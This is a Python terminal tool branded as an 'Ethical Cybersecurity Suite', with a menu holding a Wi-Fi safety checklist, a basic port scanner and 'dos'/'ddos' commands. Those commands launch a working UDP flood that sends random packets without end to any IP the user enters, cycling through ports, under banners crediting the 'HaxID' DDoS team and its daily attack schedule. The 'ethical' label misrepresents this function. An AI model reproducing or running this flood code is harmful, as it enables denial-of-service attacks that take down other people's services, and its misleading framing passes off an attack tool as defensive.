import os
import sys
import socket
import time
import random
from datetime import datetime

def clear_screen():
    os.system('clear')

def print_orange(text):
    print(f"\033[93m{text}\033[0m")

def live_print(text, delay=0.03):
    sys.stdout.write("\033[93m")
    for char in text:
        sys.stdout.write(char)
        sys.stdout.flush()
        time.sleep(delay)
    sys.stdout.write("\033[0m\n")

def welcome_animation():
    clear_screen()
    print_orange("==================================================")
    print_orange("     Welcome to Ethical Cybersecurity Suite       ")
    print_orange("==================================================")
    print()
    live_print("Hello Loran... Ready for a secure and ethical session today? 🛡️")
    time.sleep(1.0)

def wifi_legal_guide():
    clear_screen()
    print_orange("==================================================")
    print_orange(" [!] Legal Wi-Fi Network Assessment Guide")
    print_orange("==================================================")
    print()
    live_print("Here is everything you can legally do on your own network:\n")
    
    print_orange("1. [Device Discovery]: Identify all connected devices on your router to check for intruders.")
    print_orange("2. [Encryption Check]: Verify that your router uses secure protocols (WPA2-AES or WPA3).")
    print_orange("3. [Router Port Audit]: Ensure sensitive remote management ports (like Telnet/SSH) are closed.")
    print_orange("4. [Signal & Latency Test]: Measure connection stability and packet loss (Ping tests).")
    print_orange("5. [WPS Audit]: Ensure WPS (Wi-Fi Protected Setup) is disabled to prevent brute-forcing.")
    print_orange("6. [Guest Network Management]: Isolate and manage guest access to protect your main devices.")
    
    input("\n\033[93mPress Enter to return to menu...\033[0m")

def port_scanner():
    clear_screen()
    print_orange("[*] --- Ethical Port Scanner ---")
    target = input("\033[93mEnter target IP or Domain (e.g., 127.0.0.1): \033[0m").strip()
    
    try:
        target_ip = socket.gethostbyname(target)
    except socket.gaierror:
        print_orange("[-] Hostname could not be resolved.")
        input("\nPress Enter to continue...")
        return

    print_orange(f"\nScanning target: {target_ip}")
    ports = [21, 22, 23, 25, 53, 80, 110, 443, 445, 3306, 8080]
    
    for port in ports:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.5)
        result = s.connect_ex((target_ip, port))
        if result == 0:
            print_orange(f"[+] Port {port}: OPEN")
        s.close()
        
    input("\n\033[93mPress Enter to return to menu...\033[0m")

def run_attack_tool():
    """الدالة الخاصة بتشغيل كود الهجوم مع تفعيل العودة للقائمة"""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    bytes_data = random._urandom(1490)
    os.system('clear')

    def mengetik(s):
        for c in s + '\n':
            sys.stdout.write(c)
            sys.stdout.flush()
            time.sleep(random.random() * 0.1)

    mengetik('\x1b[31;1m<|\x1b[32;1m-----#~\x1b[36;1m$ \x1b[32;1mSelamat datang di tool DDOS attack by \x1b[36;1mHaxID \x1b[32;1msilahkan pergunakan dengan bijak\x1b[34;1m*')
    print()
    time.sleep(1)

    mengetik('\x1b[31;1m<|\x1b[32;1m-----#~\x1b[36;1m$ \x1b[36;1mJadwal DDOS attack Team \x1b[94mHaxID \x1b[36;1msetiap Hari jam \x1b[31;1m21:00 \x1b[36;1mdengan sabar')
    print()
    time.sleep(2)

    mengetik('\x1b[31;1m<|\x1b[32;1m-----#~\x1b[36;1m$ \x1b[95mTarget : \x1b[31;1mContohTarget.com \x1b[32;1m(\x1b[31;1m0.0.0.0 {80}\x1b[32;1m)')
    time.sleep(1)
    print()

    toolbar_width = 50
    sys.stdout.write('[%s]' % ('-' * toolbar_width))
    sys.stdout.flush()

    for i in range(toolbar_width):
        sys.stdout.write('\r')
        sys.stdout.flush()
        sys.stdout.write('[')
        sys.stdout.write('#' * (i + 1))
        sys.stdout.flush()
        time.sleep(0.1)

    time.sleep(2)
    os.system('clear')

    print('\x1b[94m_     _ \x1b[91m       \x1b[95m.-.     oo\x1b[92m_    ')
    print('\x1b[94m  /||_  \x1b[91m/||_   \x1b[95m c(O_O)c  \x1b[92m/  _)-< ')
    print("\x1b[94m/o_)  /o\x1b[91m_)  ,'.\x1b[95m---.`, \\__\x1b[92m `.  ")
    print('\x1b[94m  / |(\\ \x1b[91m/ |(\\ /\x1b[95m /|_|_|\\ /\x1b[92m   `. | ')
    print('\x1b[94m  | | ))\x1b[91m| | ))|\x1b[95m \\_____/ |\x1b[92m   _| | ')
    print("\x1b[94m  | |// \x1b[91m| |// '\x1b[95m. `---' .`\x1b[92m,-'   | ")
    print("\x1b[94m  \\__/  \x1b[91m\\__/   \x1b[95m `-...-' (\x1b[92m_..--'  ")
    print('                                \x1b[95m.-. \x1b[91m.-. \x1b[92m.-. \x1b[94m.-. \x1b[95m.-. \x1b[36;1m. . ')
    print('                                \x1b[95m|-| \x1b[91m |  \x1b[92m |  \x1b[94m|-| \x1b[95m|   \x1b[36;1m|<  ')
    print("                                \x1b[95m` ' \x1b[91m '  \x1b[92m '  \x1b[94m` ' \x1b[95m`-' \x1b[36;1m' ` ")
    print()
    print('\x1b[94m===================== \x1b[91m=====================')
    print()
    print('\x1b[92mAuthor   : \x1b[36;1mAsecC|~|eror404')
    print('\x1b[92mTeam     : \x1b[36;1mHaxID')
    print('\x1b[92mgithub   : \x1b[36;1mhttps://github.com/muhammadfathul')
    print('\x1b[92mFacebook : \x1b[36;1mhttps://www.facebook.com/komaro.bae')
    print()
    print('\x1b[92m===================== \x1b[95m=====================')
    print()

    ip_target = input('\x1b[34;1m<|\x1b[91m-----#~\x1b[32;1m$ \x1b[36;1mIP Target : ')
    port_target = int(input('\x1b[34;1m<|\x1b[91m-----#~\x1b[32;1m$ \x1b[36;1mPort      : '))

    os.system('clear')

    for num in range(1, 101):
        time.sleep(0.1)
        print('\x1b[94mPersiapan \x1b[91m%d \x1b[92mMenyerang' % num)
        print(ip_target)

    time.sleep(3)
    os.system('clear')
    print('\x1b[31;1mAttacking.......\x1b[95m*\x1b[32;1m')
    print(ip_target)
    print("\n\033[93m[!] Press Ctrl + C at any time to stop and return to main menu.\033[0m\n")
    time.sleep(2)

    sent = 0
    try:
        while True:
            sock.sendto(bytes_data, (ip_target, port_target))
            sent = sent + 1
            port_target = port_target + 1
            print('\x1b[32;1mMengirim \x1b[31;1m%s \x1b[34;1mpaket ke \x1b[31;1m%s \x1b[36;1mLewat port\x1b[31;1m:%s' % (sent, ip_target, port_target))
            if port_target == 65534:
                port_target = 1
    except KeyboardInterrupt:
        print("\n\n\033[93m[+] Attack stopped. Returning to main menu...\033[0m")
        time.sleep(1.5)

def main_menu():
    welcome_animation()
    while True:
        clear_screen()
        print_orange("========================================")
        print_orange("       SecTool-Mini Main Menu           ")
        print_orange("========================================")
        print()
        
        live_print("wifie")
        print("\n\n")
        
        live_print("dos")
        print("\n\n")
        
        live_print("ddos")
        print("\n\n")
        
        print_orange("scanner  - Run Port Scanner")
        print_orange("exit     - Exit the tool")
        print()
        
        choice = input("\033[93mType a command (e.g., wifie): \033[0m").strip().lower()
        
        if choice == 'wifie':
            wifi_legal_guide()
        elif choice == 'dos' or choice == 'ddos':
            run_attack_tool()
        elif choice == 'scanner':
            port_scanner()
        elif choice == 'exit':
            print_orange("\nExiting tool. Stay ethical!")
            sys.exit(0)
        else:
            print_orange("[-] Invalid command, please type the exact word.")
            input("\n\033[93mPress Enter to continue...\033[0m")

if __name__ == "__main__":
    try:
        main_menu()
    except KeyboardInterrupt:
        print_orange("\n\n[-] Program interrupted by user. Exiting...")
        sys.exit(0)

